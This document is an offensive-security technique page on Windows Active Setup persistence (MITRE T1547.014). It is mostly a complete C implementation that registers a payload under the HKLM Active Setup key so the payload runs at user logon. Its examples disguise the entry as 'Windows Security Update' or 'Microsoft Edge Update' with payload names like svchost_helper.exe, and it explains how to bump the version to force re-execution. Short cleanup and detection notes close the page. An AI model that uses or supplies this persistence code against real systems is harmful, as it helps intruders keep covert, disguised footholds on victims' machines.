# Active Setup Persistence

## Overview

Active Setup is a Windows mechanism that runs per-user initialization tasks at logon. By adding a component to `HKLM\SOFTWARE\Microsoft\Active Setup\Installed Components\{GUID}`, the `StubPath` command executes once per user (when their per-user HKCU version doesn't exist or has a lower version number).

- **MITRE ATT&CK**: T1547.014
- **Privilege**: Administrator (HKLM write required)
- **Trigger**: Each user's first logon after the component is registered (or when version is bumped)
- **Stealth**: Medium — less monitored than Run keys, but Autoruns detects it

## Registry Structure

```
HKLM\SOFTWARE\Microsoft\Active Setup\Installed Components\{GUID}
    (Default) = "Component Display Name"
    StubPath  = "C:\path\to\payload.exe [args]"
    Version   = "1,0,0,0"
```

- **GUID**: Can be a legitimate-looking GUID or a re-used one from a deleted component
- **Version**: If HKCU has same GUID with same/higher version, StubPath won't run again. Bump version to force re-execution.
- **StubPath**: The command to execute. Runs in user context (not SYSTEM).

## Complete C Implementation

```c
#include <Windows.h>
#include <strsafe.h>
#include <shlwapi.h>
#include <objbase.h>
#include <stdio.h>

#pragma comment(lib, "Shlwapi.lib")
#pragma comment(lib, "Advapi32.lib")
#pragma comment(lib, "Ole32.lib")

#define ACTIVE_SETUP_PATH   L"SOFTWARE\\Microsoft\\Active Setup\\Installed Components"
#define STUBPATH_VALUE      L"StubPath"
#define VERSION_VALUE       L"Version"
#define MAX_CMD_LEN         2048
#define MAX_SUBKEY_LEN      512
#define GUID_STRING_LEN     39

static BOOL IsProcessElevated(void) {
    HANDLE hToken = NULL;
    TOKEN_ELEVATION Elevation = { 0 };
    DWORD dwLen = 0;
    BOOL bElevated = FALSE;
    OpenProcessToken(GetCurrentProcess(), TOKEN_QUERY, &hToken);
    GetTokenInformation(hToken, TokenElevation, &Elevation, sizeof(TOKEN_ELEVATION), &dwLen);
    bElevated = Elevation.TokenIsElevated;
    if (hToken) CloseHandle(hToken);
    return bElevated;
}

// Generate a random GUID string: {xxxxxxxx-xxxx-xxxx-xxxx-xxxxxxxxxxxx}
static BOOL GenerateGuidString(OUT LPWSTR pszGuid, IN SIZE_T cchGuid) {
    GUID guid = { 0 };
    if (cchGuid < GUID_STRING_LEN) return FALSE;
    CoCreateGuid(&guid);
    StringCchPrintfW(pszGuid, cchGuid,
        L"{%08lX-%04X-%04X-%02X%02X-%02X%02X%02X%02X%02X%02X}",
        guid.Data1, guid.Data2, guid.Data3,
        guid.Data4[0], guid.Data4[1], guid.Data4[2], guid.Data4[3],
        guid.Data4[4], guid.Data4[5], guid.Data4[6], guid.Data4[7]);
    return TRUE;
}

static BOOL SetRegistryValue(IN HKEY hRoot, IN LPCWSTR pszSubKey,
    IN LPCWSTR pszValueName, IN LPCWSTR pszData) {
    HKEY hKey = NULL;
    DWORD dwDisposition = 0;
    LSTATUS STATUS = ERROR_SUCCESS;
    DWORD dwDataLength = (lstrlenW(pszData) + 1) * sizeof(WCHAR);

    STATUS = RegCreateKeyExW(hRoot, pszSubKey, 0, NULL,
        REG_OPTION_NON_VOLATILE, KEY_SET_VALUE, NULL, &hKey, &dwDisposition);
    if (STATUS == ERROR_SUCCESS)
        STATUS = RegSetValueExW(hKey, pszValueName, 0, REG_SZ,
            (PBYTE)pszData, dwDataLength);
    if (hKey) RegCloseKey(hKey);
    return (STATUS == ERROR_SUCCESS);
}

BOOL InstallActiveSetupComponent(
    IN LPCWSTR pszGuid,         // GUID string or NULL to auto-generate
    IN LPCWSTR pszComponentName,// Display name (shown in Autoruns)
    IN LPCWSTR pszBinaryPath,   // Payload executable path
    IN LPCWSTR pszArgs,         // Optional arguments (may be NULL)
    IN LPCWSTR pszVersion       // Version string e.g. L"1,0,0,0"
) {
    WCHAR szSubKey[MAX_SUBKEY_LEN] = { 0 };
    WCHAR szStubPath[MAX_CMD_LEN]  = { 0 };
    WCHAR szAutoGuid[GUID_STRING_LEN] = { 0 };
    LPCWSTR pszTargetGuid = pszGuid;

    if (!IsProcessElevated()) {
        printf("[!] Active Setup requires Administrator privileges\n");
        return FALSE;
    }

    if (!pszTargetGuid) {
        GenerateGuidString(szAutoGuid, GUID_STRING_LEN);
        pszTargetGuid = szAutoGuid;
        printf("[i] Generated GUID: %ws\n", pszTargetGuid);
    }

    // Build subkey path
    StringCchPrintfW(szSubKey, MAX_SUBKEY_LEN, L"%s\\%s",
        ACTIVE_SETUP_PATH, pszTargetGuid);

    // Build StubPath command line
    if (pszArgs && lstrlenW(pszArgs) > 0)
        StringCchPrintfW(szStubPath, MAX_CMD_LEN, L"\"%s\" %s", pszBinaryPath, pszArgs);
    else
        StringCchPrintfW(szStubPath, MAX_CMD_LEN, L"\"%s\"", pszBinaryPath);

    printf("[i] SubKey: HKLM\\%ws\n", szSubKey);
    printf("[i] StubPath: %ws\n", szStubPath);

    // Set component name (default value of key)
    if (pszComponentName)
        SetRegistryValue(HKEY_LOCAL_MACHINE, szSubKey, L"", pszComponentName);

    // Set StubPath
    SetRegistryValue(HKEY_LOCAL_MACHINE, szSubKey, STUBPATH_VALUE, szStubPath);

    // Set Version
    SetRegistryValue(HKEY_LOCAL_MACHINE, szSubKey, VERSION_VALUE,
        pszVersion ? pszVersion : L"1,0,0,0");

    printf("[+] Active Setup component installed\n");
    return TRUE;
}
```

## Usage Examples

```c
// Auto-generate GUID, disguise as Windows component
InstallActiveSetupComponent(
    NULL,                               // Auto-generate GUID
    L"Windows Security Update",         // Component name
    L"C:\\ProgramData\\agent.exe",      // Payload
    NULL,                               // No args
    L"1,0,0,0"                          // Version
);

// Use a specific known-unused GUID
InstallActiveSetupComponent(
    L"{DEADBEEF-1234-5678-ABCD-000000000001}",
    L"Microsoft Edge Update",
    L"C:\\Windows\\Tasks\\svchost_helper.exe",
    L"--background",
    L"2,0,0,1"
);
```

## Re-triggering

Bump the version to force re-execution on next logon:
```c
// Update version from 1,0,0,0 → 2,0,0,0
SetRegistryValue(HKEY_LOCAL_MACHINE, szSubKey, L"Version", L"2,0,0,0");
```

## Cleanup

```powershell
# Remove specific GUID component
Remove-Item -Path "HKLM:\SOFTWARE\Microsoft\Active Setup\Installed Components\{YOUR-GUID}" -Recurse -Force

# Also clean HKCU mirror if it exists (prevents re-triggering on same user)
Remove-Item -Path "HKCU:\Software\Microsoft\Active Setup\Installed Components\{YOUR-GUID}" -Recurse -Force
```

## Detection Notes

- Autoruns.exe (Sysinternals) enumerates Active Setup components
- Sysmon Event ID 13: Registry value set under Active Setup path
- Any GUID not matching a known Microsoft component is suspicious
- Payload runs as the logged-on user (not SYSTEM)
